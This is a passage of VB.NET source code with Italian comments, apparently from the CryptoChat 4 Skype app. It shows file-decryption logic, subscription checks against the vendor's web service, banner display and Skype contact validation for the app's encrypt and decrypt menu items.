            ' ' PER DEBUG:
            ' File.WriteAllText("C:\Documents and Settings\LF\Documenti\Visual Studio 2005\Projects\" & _
            '"LFCryptoChat4_CryptaDecryptaFILES\LFCryptoChat4_CryptaDecryptaFILES\" & _
            '"Appoggio\CryptoFiles_prove\strParteDiDestra.crypto", strParteDiDestra, _
            ' System.Text.Encoding.Default)


            strParteDiSinistraConEstensione = Microsoft.VisualBasic.Left( _
            strFileDecryptato1, _
            (Len(strFileDecryptato1) - _
            Len(strParteDiDestra) - Len(strDelimitatoreFiles)))


            ' RECUPERA L'ESTENSIONE DEL FILE DAL FILE CRYPTATO
            ' (QUESTA POI SERVE PER SALVARE IL FILE DECRYPTATO)
            '*****************************************************
            strEstensione = _
            FROMDxTOSx_ReturnDx(strParteDiSinistraConEstensione, _
            ".")


            ' ISOLA FINALMENTE I BYTES DEL FILE (SENZA IL PUNTO E ESTENSIONE)
            '*****************************************************************
            strParteDiSinistra = Microsoft.VisualBasic.Left( _
            strParteDiSinistraConEstensione, _
            (Len(strParteDiSinistraConEstensione) - _
            Len(strEstensione) - 1))


            ''PER Debug 
            'File.WriteAllText("C:\Documents and Settings\LF\Documenti\Visual Studio 2005\Projects\" & _
            '      "LFCryptoChat4_CryptaDecryptaFILES\LFCryptoChat4_CryptaDecryptaFILES\" & _
            '      "Appoggio\CryptoFiles_prove\strParteDiSinistra.crypto", _
            '      strParteDiSinistra, System.Text.Encoding.Default)



            'Exit Sub


            ' METTE IL VALORE CORRETTO NELLA STRINGA strBytesDaDecryptareConChiaviUtente
            strBytesDaDecryptareConChiaviUtente = strParteDiSinistra


            Dim bytBytesDaDecryptareConChiaviUtente As Byte()


            ' CONVERTE LA STRINGA IN BYTES PER POTERLA SCRIVERE CORRETTAMENTE
            '*******************************************************************
            bytBytesDaDecryptareConChiaviUtente = _
            System.Text.Encoding.Default.GetBytes(strBytesDaDecryptareConChiaviUtente)


            'SCRIVE IN BYTES IL FILE TEMPORANEO 5 DA DECRYPTARE CON CHIAVE UTENTE
            '***************************************************************
            IO.File.WriteAllBytes( _
            PathApplication & "\tmp\CryptoFilesTMP5.crypto", _
            bytBytesDaDecryptareConChiaviUtente)




            ' QUESTO E' ERRATISSIMO !!!!!!!!
            '******************************************************
            '
            ' NON DEVE DECRYPTARE CON LE CHIAVI DEL MESSAGGIO
            ' MA CON LE CHIAVI DEL DESTINATARIO : 

            ' SE NO CHIUNQUE PUO DECRYPTARLE !!!!!

            ' DA CANCELLARE!!!!


            ' '*******************************************************************
            ' '*******************************************************************
            ' ' INIZIO RECUPERO CHIAVI UTENTE DAL FILE CRYPTATO



            ' ' QUESTO SERVE PER PROVARE SE SI RIESCE A DECRYTARE LE CHIAVI CORRET
            ' ' E A DECRYPTARE IL FILE DALLE CHIAVI CONTENUTE NEL FILE CRYPTATO!
            ' ' VA A METTERE NEI CONTROLLI TESTO LE CHIAVI PRESE DAL FILE CRYPTATO
            ' '
            ' ' SERVE ANCHE PER IN FUTURO SE DOBBIAMO DECRYPTARE FILE DI ALTRI !!!
            ' '
            ' ' **** DA OMETTERE  IN CRYPTO CHE NON SERVE !!!! ****
            ' '
            ' '********************************************
            ' ' QUESTI INVECE SONO I BYTES DELLE CHIAVI DA DECRYPTARE CON LA
            ' ' 1° CHIAVE DI CRYPTO PER FILES
            ' ' 
            ' '***********************************

            ' ' LA PARTE DELLE CHIAVI LA ABBIAMO GIA ISOLATA PIU SOPRA NEL CODICE
            ' ' E QUI LA UGUAGLIAMO ALLA RISPETTIVA STRINGA
            ' strBytesDaDecryptareChiaviUtenteConSecondaChiaveCrypto = strParteDiDestra




            ' Dim bytChiaviDaDecryptareConChiaveCrypto1 As Byte()

            ' ' CONVERTE LA STRINGA IN BYTES PER POTERLA SCRIVERE CORRETTAMENTE
            ' ' (queste sono le chiavi cryptate)
            ' '*******************************************************************
            ' bytChiaviDaDecryptareConChiaveCrypto1 = _
            ' System.Text.Encoding.Default.GetBytes( _
            ' strBytesDaDecryptareChiaviUtenteConSecondaChiaveCrypto)


            ' ' QUI SCRIVE IL FILE IN BYTES DELLE CHIAVI CRYPTATE
            ' '***************************************************
            ' File.WriteAllBytes( _
            ' PathApplication & "\tmp\CryptoFilesTMP6.crypto", _
            'bytChiaviDaDecryptareConChiaveCrypto1)


            ' Dim bytChiaviDecryptateConChiaveCrypto1 As Byte()

            ' ' DECRYPTA LE CHIAVI IN FILE TEMPORANEO 6 (CON KeysCryptoChat4Skype4Files1)
            ' '*****************************************
            ' bytChiaviDecryptateConChiaveCrypto1 = objLFCrypto.DecryptFileFromBytes( _
            ' PathApplication & "\tmp\CryptoFilesTMP6.crypto", _
            ' KeysCryptoChat4Skype4Files1)



            ' ' CANCELLA IL FILE TEMPORANEO 6
            ' Try

            '     Kill(PathApplication & "\tmp\CryptoFilesTMP6.crypto")

            ' Catch ex As Exception

            ' End Try




            ' ' CONVERTE LE CHIAVI DA BYTE A STRINGA E LE
            ' ' METTE (IN CHIARO NEL RELATIVO CAMPO TESTO)
            ' '****************************************
            ' Dim strUsersKeys As String

            ' strUsersKeys = _
            ' System.Text.Encoding.Default.GetString( _
            ' bytChiaviDecryptateConChiaveCrypto1)

 
            ' '***********************************************************************
            ' '************************************************************************
            ' ' FINE RECUPERO CHIAVI UTENTE DAL FILE CRYPTATO





            'QUESTO E' GIUSTO !!!!!
            '
            '********************************

            Dim strUsersKeys As String

            ' QUESTE SONO LE CHIAVI DEL DESTINATARIO E SERVONO
            ' PER DECRYPTARE IL FILE: SOLO IL DESTINATARIO
            ' PUO DECRYPTARLO !!!!
            strUsersKeys = _
            SelectedPublicKeyCryptaFile & SelectedPrivateKeyCryptaFile




            Dim bytFileDecryptatiFinale As Byte()


            ' RECUPERIAMO I BYTES IN CHIARO DEL FILE FINALE DECRYPTATO
            ' CON CHIAVI UTENTE
            '**************************************************
            bytFileDecryptatiFinale = objLFCrypto.DecryptFileFromBytes( _
            PathApplication & "\tmp\CryptoFilesTMP5.crypto", _
            strUsersKeys)




            ' CANCELLA IL FILE TEMPORANEO 5
            '************************************
            Try

                Kill(PathApplication & "\tmp\CryptoFilesTMP5.crypto")

            Catch ex As Exception

            End Try



            '' CANCELLA SE ESISTE IL FILE DECRYPTATO VECCHIO
            ''************************************************
            'Try

            '    Kill(NomeDirUtente & "\" & _
            '    Replace(Replace(NomefileUtente, "_CRYPTO", ""), ".crypto", "") & "." & strEstensione)

            'Catch ex As Exception

            'End Try




            'MsgBox(NomeDirUtente & "\" & Replace(Replace(NomefileUtente, "_CRYPTO", ""), ".crypto", "") & _
            '   "." & strEstensione)


            My.Computer.Audio.PlaySystemSound(Media.SystemSounds.Beep)



            ' SE IL FILE ESISTE CHIEDE ALL'UTENTE SE VUOLE SOVRASCRIVERLO
            If IO.File.Exists(NomeDirUtente & "\" & Replace(Replace(NomefileUtente, "_CRYPTO", ""), ".crypto", "") & _
               "." & strEstensione) Then



                'VUOI SOVRASCIVERE IL FILE ?
                '*********************************************************
                Dim msg As String
                Dim title As String
                Dim style As MsgBoxStyle
                Dim response As MsgBoxResult
                msg = "The decrypted file exist: You want to rewrite it ?"   ' Define message.
                style = MsgBoxStyle.DefaultButton2 Or _
                   MsgBoxStyle.Question Or MsgBoxStyle.YesNo
                title = "Confirm Message"   ' Define title.
                ' Display message.
                response = MsgBox(msg, style, title)


                If response = MsgBoxResult.Yes Then   ' User chose Yes.


                    ' SCRIVE FINALMENTE IL FILE DECRYPTATO FINALE
                    ' (+ PUNTO + ESTENSIONE PRESA DAL FILE CRYPTATO)
                    '*********************************************
                    IO.File.WriteAllBytes( _
                    NomeDirUtente & "\" & _
                    Replace(Replace(NomefileUtente, "_CRYPTO", ""), ".crypto", "") & _
                    "." & strEstensione, _
                    bytFileDecryptatiFinale)



                Else

                    ' AGGIUNGE UN GUID AL NOME PER NON SOVRASCRIVERE IL FILE
                    '************************************************
                    ' SCRIVE FINALMENTE IL FILE DECRYPTATO FINALE
                    ' (+ PUNTO + ESTENSIONE PRESA DAL FILE CRYPTATO)
                    '*********************************************
                    IO.File.WriteAllBytes( _
                    NomeDirUtente & "\" & _
                    Replace(Replace(NomefileUtente, "_CRYPTO", ""), ".crypto", "") & _
                    "_" & Guid.NewGuid.ToString & "." & strEstensione, _
                    bytFileDecryptatiFinale)

                End If



            Else

                ' SCRIVE FINALMENTE IL FILE DECRYPTATO FINALE
                ' (+ PUNTO + ESTENSIONE PRESA DAL FILE CRYPTATO)
                '*********************************************
                IO.File.WriteAllBytes( _
                NomeDirUtente & "\" & _
                Replace(Replace(NomefileUtente, "_CRYPTO", ""), ".crypto", "") & _
                "." & strEstensione, _
                bytFileDecryptatiFinale)


            End If


            



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



            Return "OK"



        Catch ex As Exception


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default

            Return "The crypted file is not valid !!!"


        End Try


        

    End Function

    Private Sub DecryptAFileToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles DecryptAFileToolStripMenuItem.Click




     
        Try


            ' rivisualizza crypto per fare vedere pubblicità
            Me.WindowState = FormWindowState.Normal

            Me.Show()
            Me.Refresh()



            ' cursore CLESSIDRA
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor


            If IsWebAccessible() = True Then



                ' se i banner sono abilitati , li visualizza
                If BannerAbilitati = "TRUE" Then


                    '********************
                    'setta address URL del banner corrispondente
                    ' alla pagina della CRYPTO'S Utilities
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_DECRYPTAFILE.html"


                Else


                    ' SE I BANNER SONO DISABILITATI,
                    ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                    ' (SENZA PUBBLICITA') SUL SERVER 
                    '*************************************
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"

                    'address = _
                    '"http://www.cryptochat4.com/skype/banner/banner_MY.html"



                End If


                

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default

            Else

                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))
                wbBanner.Refresh()


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            End If


            


            '' rivisualizza crypto per fare vedere pubblicità
            'Me.WindowState = FormWindowState.Normal

            'Me.Show()

            



            ' CONTROLLA SE HO SELEZIONATO UN CONTATTO
            '*******************************************************
            If AxSkypeContactList1.Selection.Count = 0 Then


                MsgBox("For Decrypt a file, You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)
                Exit Sub


            Else


                ' SE HO SELEZIONATO UN CONTATTO CONTROLLA CHE ESISTA
                ' LA CHIAVE
                '***********************************************

                ' SE L'ICONA DELLA CHIAVE E' ABILITATA VUOL
                ' DIRE CHE NON ESISTE CHIAVE PER CUI .....
                If tsbGeneratePK.Enabled = True Then


                    MsgBox("For Decrypt a file, You MUST generate a Random Key for the selected contact !!!", MsgBoxStyle.Information)
                    Exit Sub


                    ' se la chiave è DISABILITATA
                Else


                    ' QUI DEVE VALUTARE SE E' UN CONTATTO SKYPE OUT
                    '*******************************************
                    If AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


                        MsgBox("For Decrypt a file, You cannot select a Skype-Out contacts !!!", MsgBoxStyle.Information)
                        Exit Sub

                    End If


                End If

            End If



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
            ' SOLO SE IL SERVER E' SU....
            '*******************************************
            If IsWebAccessible() = True Then



                ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
                '*******************************************


                Dim wsLFSendMail As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti 'wsLFSkypeCryptoChatSendMail.file_manager 'LFSoftwareMonitor.ScriviDatiSoftwareRemoti
                Dim risposta As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                risposta = wsLFSendMail.ControllaAbbonamentoCryptoUtility( _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta, _
                SkypeUserLoggedHandle, _
                My.Application.Info.Version.ToString)


                If risposta = "TRUE" Then


                    ' VA AVANTI ....


                ElseIf risposta = "LICENZA_SCADUTA" Then



                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "your subscription to Crypto Utilities expired: please, renew it from: " & _
                    "http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    Exit Sub

                ElseIf risposta = "LICENZA_DISABILITATA" Then


                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "this feature is not currently enabled (Crypto Utilities): please, " & _
                    "buy it from: http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    Exit Sub


                ElseIf risposta = "VERSIONE_DISMESSA" Then


                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                        "this feature is not currently enabled (Crypto Utilities) because your version of CryptoChat 4 Skype (" & My.Application.Info.Version.ToString & ") are discontinued: please, " & _
                        "upgrade it from: http://www.cryptochat4.com, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    Exit Sub




                Else



                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    ' SE HA RISPOSTO FALSE , IL WS NON HA TROVATO IL NICK
                    ' SKYPE PER CUI MESSAGGIO DI FARMELO SAPERE!
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "There is a problem with your Crypto account. " & _
                    "Please, let the CryptoChat 4 team know by sending an " & _
                    "e-mail with your Crypto ID to " & _
                    "<email removed>, Thank you!", MsgBoxStyle.Critical)



                    '' NON C'è CONNESSIONE LANCIA IL BANNER LOCALE
                    ''********************************************
                    'Try

                    '    address = _
                    '     My.Computer.FileSystem.CurrentDirectory & "\" & _
                    '     "banner_LOCAL.html"

                    '    ' lancia il browser
                    '    wbBanner.Navigate(New Uri(address))
                    '    wbBanner.Refresh()


                    'Catch ex1 As Exception

                    'End Try



                    Exit Sub

                    ' POTREBBE ESSERE ANCHE CHE :
                    '*************************
                    ' SE IL SERVER HA RISPOSTO FALSE ERRORE SU ACCOUNT ....

                    ' SI PUO REMMARE E LASCIAR CRYPTARE LO STESSO...VALUTARE!


                End If





                ' SE IL SERVER NON E' RAGGIUNGIBILE NON CONTROLLA LE LICENZE
                ' E LASCIA FUZNIONARE LE CRYPTO UTILITIES
            Else



                '...VA AVANTI



            End If


 


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



            ' QUI MESSAGGIO CHE INFORMA UTENTE SE VUOLE DECRYPTARE UN FILE RICEVUTO
            ' DAL MITTENTE SELEZIONATO SUL OCX CONTACTS
            '*********************************************************
            Dim msg As String
            Dim title As String
            Dim style As MsgBoxStyle
            Dim response As MsgBoxResult
            msg = "Do you want to decrypt the file received from the selected contact ? (" & SkypeUserSelected & ")"   ' Define message.
            style = MsgBoxStyle.DefaultButton2 Or _
               MsgBoxStyle.Question Or MsgBoxStyle.YesNo
            title = "Confirm Message"   ' Define title.
            ' Display message.
            response = MsgBox(msg, style, title)


            If response = MsgBoxResult.Yes Then   ' User chose Yes.

                '...va avanti

                ' FISSA LE CHIAVI PER UTENTE SELEZIONATO
                SelectedPublicKeyCryptaFile = SelectedPublicKey
                SelectedPrivateKeyCryptaFile = SelectedPrivateKey


            Else

                ' esce
                Exit Sub


            End If






            ' SE PASSA TUTTI I CONTROLLI ...PUO' ANDARE AVANTI!
            '*****************************************************



            ' DISABILITO I MENU DEL DECRYPTA FILE per decryptare 1 file alla volta
            DecryptAFileToolStripMenuItem.Enabled = False
            DecryptAFileToolStripMenuItem1.Enabled = False





            ' PER PRIMA COSA APRIAMO OPEN DIALOG PER SCEGLIERE
            ' IL FILE DA DECRYPTARE (.crypto)
            '*************************************************
            OpenFileDialogScegliFile.InitialDirectory = PathApplication & "\tmp"
            OpenFileDialogScegliFile.DefaultExt = "*.crypto"
            OpenFileDialogScegliFile.Filter = "CRYPTO files (*.crypto) |*.crypto"




            ' SE HO PREMUTO CANCEL ESCO
            If OpenFileDialogScegliFile.ShowDialog = _
            Windows.Forms.DialogResult.Cancel Then


                ' RIABILITO I MENU DEL DECRYPTA FILE
                DecryptAFileToolStripMenuItem.Enabled = True
                DecryptAFileToolStripMenuItem1.Enabled = True

                Exit Sub

            End If




            'SETTA IL NOME DEL FILE
            PathENomeFileDaDecryptare = OpenFileDialogScegliFile.FileName


            ' RECUPERA IL NOME FILE
            NomefileUtente = FROMDxTOSx_ReturnDx(PathENomeFileDaDecryptare, "\")

            ' RECUPERA SOLO IL NOME DIR
            NomeDirUtente = Replace( _
            OpenFileDialogScegliFile.FileName, NomefileUtente, "")

            ' QUI TOGLIE IL \ IN FONDO
            NomeDirUtente = Microsoft.VisualBasic.Left(NomeDirUtente, _
            (Len(NomeDirUtente) - 1))



            '' LANCIA IL BWDECRYPTA CHE DECRYPTA
            'BWDecrypta.RunWorkerAsync()

            'Exit Sub





            Dim risposta1 As String


            ' LANCIA LA FUNZIONE CHE CRYPTA IL FILE NELLA DIR SCELTA
            ' DALL'UTENTE DOVE C'è IL FILE DA CRYPTARE
            '***************************************************
            risposta1 = DecryptaFile(PathENomeFileDaDecryptare, NomefileUtente)


            If risposta1 <> "OK" Then

                MsgBox(risposta1, MsgBoxStyle.Critical)


                ' RIABILITO I MENU DEL DECRYPTA FILE
                DecryptAFileToolStripMenuItem.Enabled = True
                DecryptAFileToolStripMenuItem1.Enabled = True


                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default

                Exit Sub

            End If


            MsgBox("The file has been decrypted successfully !!!", MsgBoxStyle.Information)


            ' RIABILITO I MENU DEL DECRYPTA FILE
            DecryptAFileToolStripMenuItem.Enabled = True
            DecryptAFileToolStripMenuItem1.Enabled = True



        Catch ex As Exception

            ' RIABILITO I MENU DEL DECRYPTA FILE
            DecryptAFileToolStripMenuItem.Enabled = True
            DecryptAFileToolStripMenuItem1.Enabled = True


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default


        End Try




    End Sub

    Private Sub CryptAFileZIPAndSendAFriendToolStripMenuItem1_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles CryptAFileZIPAndSendAFriendToolStripMenuItem1.Click


        Try



            ' rivisualizza crypto per fare vedere pubblicità
            Me.WindowState = FormWindowState.Normal

            Me.Show()
            Me.Refresh()


            ' cursore CLESSIDRA
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            If IsWebAccessible() = True Then



                ' se i banner sono abilitati , li visualizza
                If BannerAbilitati = "TRUE" Then


                    '********************
                    'setta address URL del banner corrispondente
                    ' alla pagina della CRYPTO  UTILITIES
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_CRYPTAFILE.html"


                Else


                    ' SE I BANNER SONO DISABILITATI,
                    ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                    ' (SENZA PUBBLICITA') SUL SERVER 
                    '*************************************
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"

                    'address = _
                    '"http://www.cryptochat4.com/skype/banner/banner_MY.html"



                End If


               
                ' lancia il browser
                wbBanner.Navigate(New Uri(address))


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            Else

                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))
                wbBanner.Refresh()


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            End If





            '' rivisualizza crypto per fare vedere pubblicità
            'Me.WindowState = FormWindowState.Normal

            'Me.Show()







            ' CONTROLLA SE HO SELEZIONATO UN CONTATTO
            '*******************************************************
            If AxSkypeContactList1.Selection.Count = 0 Then


                MsgBox("For Crypt a file, You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)
                Exit Sub


            Else


                ' SE HO SELEZIONATO UN CONTATTO CONTROLLA CHE ESISTA
                ' LA CHIAVE
                '***********************************************

                ' SE L'ICONA DELLA CHIAVE E' ABILITATA VUOL
                ' DIRE CHE NON ESISTE CHIAVE PER CUI .....
                If tsbGeneratePK.Enabled = True Then


                    MsgBox("For Crypt a file, You MUST generate a Random Key for the selected contact !!!", MsgBoxStyle.Information)
                    Exit Sub


                    ' se la chiave è DISABILITATA
                Else


                    ' QUI DEVE VALUTARE SE E' UN CONTATTO SKYPE OUT
                    '*******************************************
                    If AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


                        MsgBox("For Crypt a file, You cannot select a Skype-Out contacts !!!", MsgBoxStyle.Information)
                        Exit Sub

                    End If


                End If

            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
            ' SOLO SE IL SERVER E' SU....
            '*******************************************
            If IsWebAccessible() = True Then




                Dim wsLFSendMail As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti 'wsLFSkypeCryptoChatSendMail.file_manager 'LFSoftwareMonitor.ScriviDatiSoftwareRemoti
                Dim risposta As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                risposta = wsLFSendMail.ControllaAbbonamentoCryptoUtility( _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta, _
                SkypeUserLoggedHandle, _
                My.Application.Info.Version.ToString)


                If risposta = "TRUE" Then


                    ' VA AVANTI ....


                ElseIf risposta = "LICENZA_SCADUTA" Then



                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "your subscription to Crypto Utilities expired: please, renew it from: " & _
                    "http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub

                ElseIf risposta = "LICENZA_DISABILITATA" Then


                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "this feature is not currently enabled (Crypto Utilities): please, " & _
                    "buy it from: http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub



                ElseIf risposta = "VERSIONE_DISMESSA" Then


                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                        "this feature is not currently enabled (Crypto Utilities) because your version of CryptoChat 4 Skype (" & My.Application.Info.Version.ToString & ") are discontinued: please, " & _
                        "upgrade it from: http://www.cryptochat4.com, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com")


                    Catch ex As Exception

                    End Try


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    Exit Sub


                    ' qui il webservice ha risposto FALSE per cui ha dato un 
                    ' errore
                Else


                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default


                    ' SE HA RISPOSTO FALSE , IL WS NON HA TROVATO IL NICK
                    ' SKYPE PER CUI MESSAGGIO DI FARMELO SAPERE!
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "There is a problem with your Crypto account. " & _
                    "Please, let the CryptoChat 4 team know by sending an " & _
                    "e-mail with your Crypto ID to " & _
                    "<email removed>, Thank you!", MsgBoxStyle.Critical)



                    '' NON C'è CONNESSIONE LANCIA IL BANNER LOCALE
                    ''********************************************
                    'Try

                    '    address = _
                    '     My.Computer.FileSystem.CurrentDirectory & "\" & _
                    '     "banner_LOCAL.html"

                    '    ' lancia il browser
                    '    wbBanner.Navigate(New Uri(address))
                    '    wbBanner.Refresh()


                    'Catch ex1 As Exception

                    'End Try



                    Exit Sub

                    ' POTREBBE ESSERE ANCHE CHE :
                    '*************************
                    'SE RISPONDE FALSE L'ACCOUNT HA DATO UN ERRORE

                    ' SI PUO REMMARE E LASCIAR CRYPTARE LO STESSO...VALUTARE!


                End If





                ' IL SERVER WEB E' GIU PER CUI FA FUNZIONARE
                ' UGUALMENTE LE CRYPTO UTILITIES ....
            Else



                ' va avanti senza fare il controllo delle licenze


            End If




            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




            '........





        Catch ex As Exception

        End Try
       



    End Sub

    Private Sub ZIPADirectoryCryptAndSendAFriendToolStripMenuItem1_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles ZIPADirectoryCryptAndSendAFriendToolStripMenuItem1.Click



        Try


            ' rivisualizza crypto per fare vedere pubblicità
            Me.WindowState = FormWindowState.Normal

            Me.Show()
            Me.Refresh()


            ' cursore CLESSIDRA
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            If IsWebAccessible() = True Then



                ' se i banner sono abilitati , li visualizza
                If BannerAbilitati = "TRUE" Then


                    '********************
                    'setta address URL del banner corrispondente
                    ' alla pagina della CRYPTO  UTILITIES
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_CRYPTAFILE.html"


                Else


                    ' SE I BANNER SONO DISABILITATI,
                    ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                    ' (SENZA PUBBLICITA') SUL SERVER 
                    '*************************************
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"

                    'address = _
                    '"http://www.cryptochat4.com/skype/banner/banner_MY.html"



                End If

                
                ' lancia il browser
                wbBanner.Navigate(New Uri(address))


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            Else

                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))
                wbBanner.Refresh()


                ' cursore DEFAULT
                Me.Cursor = System.Windows.Forms.Cursors.Default


            End If





            '' rivisualizza crypto per fare vedere pubblicità
            'Me.WindowState = FormWindowState.Normal

            'Me.Show()







            ' CONTROLLA SE HO SELEZIONATO UN CONTATTO
            '*******************************************************
            If AxSkypeContactList1.Selection.Count = 0 Then


                MsgBox("For Crypt a file, You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)
                Exit Sub


            Else


                ' SE HO SELEZIONATO UN CONTATTO CONTROLLA CHE ESISTA
                ' LA CHIAVE
                '***********************************************

                ' SE L'ICONA DELLA CHIAVE E' ABILITATA VUOL
                ' DIRE CHE NON ESISTE CHIAVE PER CUI .....
                If tsbGeneratePK.Enabled = True Then


                    MsgBox("For Crypt a file, You MUST generate a Random Key for the selected contact !!!", MsgBoxStyle.Information)
                    Exit Sub


                    ' se la chiave è DISABILITATA
                Else


                    ' QUI DEVE VALUTARE SE E' UN CONTATTO SKYPE OUT
                    '*******************************************
